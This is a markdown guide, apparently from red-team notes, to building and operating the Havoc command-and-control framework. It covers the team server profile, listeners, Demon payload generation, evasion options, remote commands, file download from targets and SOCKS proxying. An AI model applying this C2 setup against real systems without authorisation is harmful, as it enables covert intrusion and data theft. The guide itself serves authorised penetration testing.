# Introduction

+ Havoc is an open-source post-exploitation command-and-control framework.
+ It has a team server (Go) and an operator client (C++ and Qt). The client is a graphical application.
+ The main agent is **Demon**. Demon connects to the team server over HTTP, HTTPS, SMB, or External C2.
+ Demon supports sleep obfuscation, indirect syscalls, and process injection. These options make the agent harder to detect.
+ A profile in the yaotl format holds the team server settings: the address, the operators, and the default listeners.
+ Use Havoc only on systems that you own or that you have written permission to test.

# How it works

```
 Operator client (Qt)          Team server (Go)             Target
+------------------+  :40056  +------------------+  HTTP/S +----------+
| sessions, graph  |<-------->| listeners        |<------->| Demon    |
| payload builder  |          | payload builder  |   SMB   | agent    |
+------------------+          +------------------+         +----------+
```

+ The operator connects to the team server with a username and a password from the profile. The team server starts the listeners and builds the payloads.
+ Demon connects to a listener and appears in the client as a session. The team server keeps the data in `Havoc/data/`. All operators on the team server see the same sessions.

## Agent behaviour

```
 Demon --> check-in at the sleep interval --> task queue --> result
```

+ Demon is a beacon. It sleeps between check-ins. `sleep` and the jitter value set the interval.
+ A long sleep is quieter. A short sleep is faster for hands-on work.

# Commands

1. **Build the team server and the client:**
```bash
$ git clone https://github.com/HavocFramework/Havoc.git
$ cd Havoc
$ make
```
+ `make` builds both parts. The client needs the Qt development packages and a C++ compiler.

2. **Start the team server:**
```bash
$ sudo ./havoc server --profile ./profiles/havoc.yaotl -v --debug
```
+ `-v` shows the events. `--debug` shows the detail. Use `-d` for the default profile without a path.
+ The team server uses TCP/40056 for the client by default.

3. **Read the profile:**
```text
Teamserver {
  Host = "0.0.0.0"
  Port = 40056
}

Operators {
  user "operator1" { Password = "ChangeMe123!" }
}

Listeners {
  Http {
    Name = "http-listener"
    Hosts = ["cdn.example.com"]
    HostBind = "0.0.0.0"
    PortBind = 443
    PortConn = 443
    Secure = true
  }
}
```
+ Change the operator password before the first start. The sample profile uses `5pider` / `Neo` and `password1234`.

4. **Start the client and connect:**
```bash
$ ./havoc client
```
+ Enter the host, the port (40056), the user, and the password. Click **Connect**.

5. **Create a listener:**
+ Open **View -> Listeners**, then click **Add**. Select HTTP, HTTPS, SMB, or External C2. Set the name, the hosts, and the bind port. Click **Save**.

6. **Build a payload:**
+ Open **Attack -> Payload**. Select the Demon agent, the listener, the architecture (x64), and the format (`Windows Exe`, `Shellcode`, `DLL`, `Service Exe`). Set the sleep time and the injection options. Click **Generate**.

7. **Run a command in a session:**
+ Select the session and use the console:
```text
Demon » shell whoami
Demon » powershell Get-Process
Demon » proc list
Demon » ls C:\Users
Demon » download C:\Users\Public\file.txt
```

8. **Start a SOCKS5 proxy through the agent:**
+ Right-click the session and select the **SOCKS5** option. Set the port and start it. Point proxychains at that port.

9. **Set the sleep time:**
```text
Demon » sleep 60 20
```
+ The first value is the interval in seconds. The second value is the jitter in percent.

## Options

+ `--profile <file>` — the yaotl profile for the team server.
+ `-d, --default` — start with the default profile.
+ `-v, --verbose` — show more events.
+ `--debug` — show debug output.
+ `--debug-dev` — build the agents in debug mode (development only).
+ Listener types: HTTP, HTTPS, SMB, External C2.
+ Payload formats: Windows Exe, Windows DLL, Windows Service Exe, Shellcode.

## Notes

+ The sample profile has default credentials. Change them before the team server is reachable from a network.
+ `make` can fail when a Qt package is missing. Read the first error in the output. The later errors are usually a result of the first one.
+ A payload must match the target. Use x64 Demon for a 64-bit Windows host.
+ Set a kill date and working hours in the listener or the payload. An agent without a limit runs until you remove it.
+ The team server and the client use TLS. A certificate warning on the first connect is usual with a self-signed certificate.
+ Kali: `apt install havoc` if your image includes the package; otherwise build from source. Arch: `yay -S havoc`.
+ Remove the agents and stop the listeners when the test ends. Keep the profile and the logs for the report.
